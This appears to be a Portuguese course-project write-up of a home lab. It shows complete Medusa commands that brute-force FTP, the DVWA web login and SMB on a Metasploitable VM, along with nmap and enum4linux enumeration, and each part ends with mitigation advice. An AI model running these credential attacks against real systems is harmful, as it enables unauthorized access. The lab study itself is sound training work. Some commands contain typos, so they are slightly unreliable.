# projeto-curso-ciber-seguran-a-santander-dio
# projeto de estudo do curso de cibersegurança santander dio
# Utilizando quebra de senhas com força bruta com medusa.
Baixando o programa oracle virtual box instalado e configurado
Baixado a iso kali instalada na oracle virtual box configurada a maquina virtual kali e a rede em rede exclusiva host only
Baixado o metaesploit instalado, configurada a maquina virtual e a rede em exclusiva host only
usado o comando **ip a** na maquina metasploit pra descobir o ip da maquina
utilizado o comando ¨**ping -3 mais o ip da maquina alvo** os pacotes foram enviados e recebidos todos os 3 as maquinas estão conectadas.
utilizado o comando no terminal do kali pra ver quais portas estão aberta e os serviços listados comando **nmap -sV -P 21,22,80,445,139 ip alvo**
Todas as portas do comando anterior retornou as portas abertas, usaremos a porta 21 ftp mais a frente.
usando o comando **ftp e ip do alvo** é retornado a informação pedindo o name
na maquina kali no terminal usado o comando **echo -e "users\nmsfadmin\nadmin\nroot" > users.txt** para criar uma lista de nomes de usuarios.
na maquina kali no terminal usado o comando **echo -e "123456\npassword\nquerty\nmsfadmin" > pass.txt´** para criar uma lista de senhas.
usado na maquina kali no terminal o comando **medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6** o retorno do comando foi sucesso ao encontrar o usuario **msfadmin** e a senha **msfadmin**
na maquina kali no terminal usado o comando ftp e ip alvo da maquina metasploit pede nome de usuario e senha ao usar o usuario e senha dp passo anterior **msfadmin** tanto pra usuario e senha o resultado que moostra é login sucefull.
concluido a força bruta de lista de senhas e usuarios com medusa.
para mitigação de invação e danos desativar serviços desnecesarios,utilizar protocolos mais modernos com autenticação forte, usar senhas nao previsiveis com muitos caracteres ,caracteres especiais,longas,imprevisiveis e alteradas periodicamente,ter bloqueio por numeros de tentativas,manter os serviços atualizados e validados, utilizar mfa,ter auditorias periodicas e monirar e informar qualquer incidente de segurnaça para a area responsavel,ter controle de acesso e configuração correta para maior segurança.ter firewal ativo  e antivirus ativo e atualizado.





*******************************************************************************************************************************************


acesssado a pagina dvwa com o ip alvo e o endereço de acesso
usado o usuario user e a senha 123
aberto a barra de navegador ao clicar com o botao de login com o uusuario e sennha ele mostra o login e senha e que o login falhou.
No terminal do kali usado os comandos **echo -e "123456\npassword\nquerty\nmsfadmin" > pass.txt´** para criar lista de senhas
e usado o comando **echo -e "users\nmsfadmin\nadmin\nroot" >users.txt** para criar lista de usuarios.
tentando fazer login no dywa.
utilizando o comando no terminal **medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username^USER^&oassword=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6**  o resultado do comando da account a found e password sucess.
login: admin senha: password
para eviar acesso web com medusa para mitigar adicionar limites de tentativas por ip.bloqueio temporario apos varias tentativas,utilizar capcha,autentificação multi fator,monitoramento de logs com alertas.

******************************************************************************************************************************************


ataque de enumeração smb  e paswaord spraying
no console do kali rodar o comando **enum4linux -a 192.168.56.102 | tee enum4_output.txt**
ele vai enumera com a ferramenta todos os paramentos de enumeração para o ip alvo e gravar toda a saida no arquivo .txt.
usar o comando no terminal **less enum4_output.txt** para arbrir o arquivo criado de enumeração


criando wordlist de usuarios
utilizar o comando no console para criar wordlist de usuarios **echo -e "user\nmsfadmin\nservuce" > smb_users.txt**
utilizar o comado no console para criar wordlist de senhas **echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt**
utilizar o comando medusa no console para achar o login e senha de acesso 
**medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50**


utilizar o comando no console do terminal do kali linux para acessar com o smbclient
**smbclient -L //192.168.56.102 -U msfadmin**
utilizar a senha **msfadmin** para acesso ao smbclient.

para mitigar riscos se dever ter senhas fortes e exípiradas regularmente,complexas e trocadas a cada periodo,autentificação multi fator,bloqueio de ips apos multiplas tentativas de login, monitoramento inteligente de log e comportamentos, segmentação da rede. serviços internos não devem ser expostos abertamente, auditorias regulares com ferramentas como o  medusa para proteger,usar scaners como openvas para antecipar vetores de ataques.


